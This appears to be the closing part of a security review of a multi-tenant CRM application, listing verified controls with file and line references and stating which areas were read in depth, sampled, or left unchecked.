- **CSRF:** cross-site mutating `/api` requests are blocked using `Sec-Fetch-Site` (`src/proxy.ts:66-87`). The exemptions are limited to webhook, SCIM, public and v1 paths (`proxy.ts:21-26`).
- **Password reset:** 32-byte random tokens, stored as SHA-256, valid 1 hour, single use; a new link replaces earlier ones; all sessions are revoked on reset; the reply is the same whether or not the account exists and doesn't wait on the email (`password-policy.ts:171-225`, `api/auth/forgot-password/route.ts:14-28`). Password strength, reuse and expiry policies are enforced (`password-policy.ts:107-115`).
- **Login:** IP and email limits, a per-user policy lockout that is checked before the password, and a dummy bcrypt compare for unknown emails (`api/auth/login/route.ts:87-120`).
- **MFA primitives:** RFC 6238 TOTP with constant-time compare (`totp.ts:85-96`); backup codes from `randomBytes` stored as bcrypt hashes (`totp.ts:103-112`, `mfa.ts:86-95`); trusted-device tokens stored as SHA-256 with a 30-day expiry (`mfa.ts:115-138`); the verify step has its own attempt limit (`api/auth/mfa/verify/route.ts:29-32`).
- **Bootstrap:** requires the env token, compared in constant time, and runs under an advisory lock (`api/auth/bootstrap/route.ts:11-26`).
- **Platform admin separation:** every `api/platform-admin/**` route calls `requirePlatformAdmin` except `exit-impersonation`, which is gated on the impersonation claim by design (grep of all route files). Impersonation needs a reason, can't be chained and lasts at most 4 h (`impersonate/route.ts:14-21`, `admin.ts:291-339`).
- **User administration:** role, team, manager and template ids are checked against the tenant (`auth-admin-postgres.ts:389-422`). User and role management is gated by `requireTenantAdmin` (`api/users/route.ts:26`, `api/roles/route.ts:23`). API keys are admin-only, refused while impersonating, and their secrets are shown once (`api-keys-postgres.ts:44-51,67`).
- **API keys:** expiry, revocation, feature flag, IP allowlist, per-key rate limit, HMAC signed mode with a timestamp, constant-time comparison, and the creator must still be active (`api-keys-postgres.ts:216-322`, `api-keys.ts:47-51`).
- **Plivo callbacks:** V3 signature over the public URL, a nonce store against replay, a 16 KB body cap, and the same 403 for every refusal (`api/integrations/telephony/plivo/[tenantId]/[action]/route.ts:65-112`, `plivo.ts:103-124`). Recordings are fetched only from `media.plivo.com` (`plivo.ts:416-417`).
- **Voice-bot ↔ CRM:** HMAC over timestamp, method, path and body; 60 s window; constant-time compare; 404 on failure (`voice-bot-service.ts:35-48`, `voice-bot-route.ts:95-100`, `voice-bot/app/crm.py:27-40`). Caddy returns 404 for `/api/internal/*` (`Caddyfile:32`), and only `/voice-bot/*` reaches the bot. Bot WebSockets need a single-use claim token (`voice-bot/app/main.py:73-140`).
- **ml-service:** no published ports and a minimal environment (`deploy/vps/docker-compose.yml:112-150`); every scoring endpoint requires the internal header (`ml-service/app/main.py:9-14,50-77`).
- **Downloads:** export, partner-invoice and report files use HMAC-signed, expiring tokens (`signed-urls.ts:23-49`) or are limited to the requester plus tenant, with an audit entry (`exports.ts:1122-1167`). Filenames go through `safeContentDispositionFilename` (`http.ts:61-64`). Storage keys can't leave the storage root (`file-storage.ts:27-40`). Application documents are typed by magic bytes and checked against tenant storage quotas (`applications-postgres.ts:209-227`).
- **XSS surface is small:** only two `dangerouslySetInnerHTML` uses, a static theme script (`app/layout.tsx:38`) and form CSS with `<` escaped (`public-form-renderer.tsx:296`, `lib/forms/custom-css.ts:5-7`). Login redirects go through `safeReturnPath` (`lib/safe-return-path.ts:6-17`).
- **Record-level access** on the paths sampled: notes (`crm.ts:606-676`), leads (`leads-postgres.ts:622-641`, scoped fetch plus field-permission sanitising), lead export (`exports.ts:374-421`), the report builder (allowlisted fields and operators, owner/team scope, `reporting-query.ts:581-585,632-760,807-829`), and the audit-log API (non-admins see only their own entries, `crm.ts:526-532`). Privacy delete is admin-only and refused while impersonating (`api/governance/gdpr/*`, `privacy-postgres.ts:180`).
- **Secrets that are encrypted:** AES-256-GCM with a versioned format and a key required in production (`secret-encryption.ts:20-47`), used for Plivo, voice and AI provider keys and marketplace app secrets. Provider secrets are masked in list responses (`communications.ts:139-140`).
- **AI:** the tenant endpoint goes through the outbound guard with `redirect: "manual"` (`ai-assistant.ts:184-192`); keys are the tenant's own and capped by budgets; there are no autonomous tool or action calls.
- **Headers:** HSTS, nosniff, Referrer-Policy, X-Frame-Options DENY plus `frame-ancestors 'none'` everywhere except the embeddable form paths, and Permissions-Policy (`Caddyfile:13-45`, `next.config.ts:54-91`).

## Coverage and limits

- **Read in depth:** auth, sessions, MFA, password flows, bootstrap, impersonation, the proxy and CSRF guard, module and role gating, exports, public forms, tracking, unsubscribe, public downloads, communications (SMTP, HTTP, webhooks), inbound, telephony and Plivo webhooks, API keys, SCIM, the outbound guard and every server-side `fetch` call site, storage, the voice-bot and ml-service auth, Caddy and compose, `next.config.ts`, dependency lockfiles, and the env templates.
- **Sampled, not exhaustive:** tenant and record isolation. I grepped every single-line `update`/`delete ... where id =` statement without a tenant filter in `lib/repositories` and `lib/server`; every hit was either tenant-checked just before or keyed by a row id the code had already loaded. About 25 route families were read end to end. A full sweep of all 663 routes, especially multi-line SQL and child-object ids, is still worth doing.
- **Not done:** git-history secret scan (no git commands allowed; CI runs gitleaks); live server checks (the Caddy version, that `AUTH_DEBUG` is unset, that `REDIS_URL` is set); a deep review of the voice-bot prompts and conversation tools; worker job payload trust.
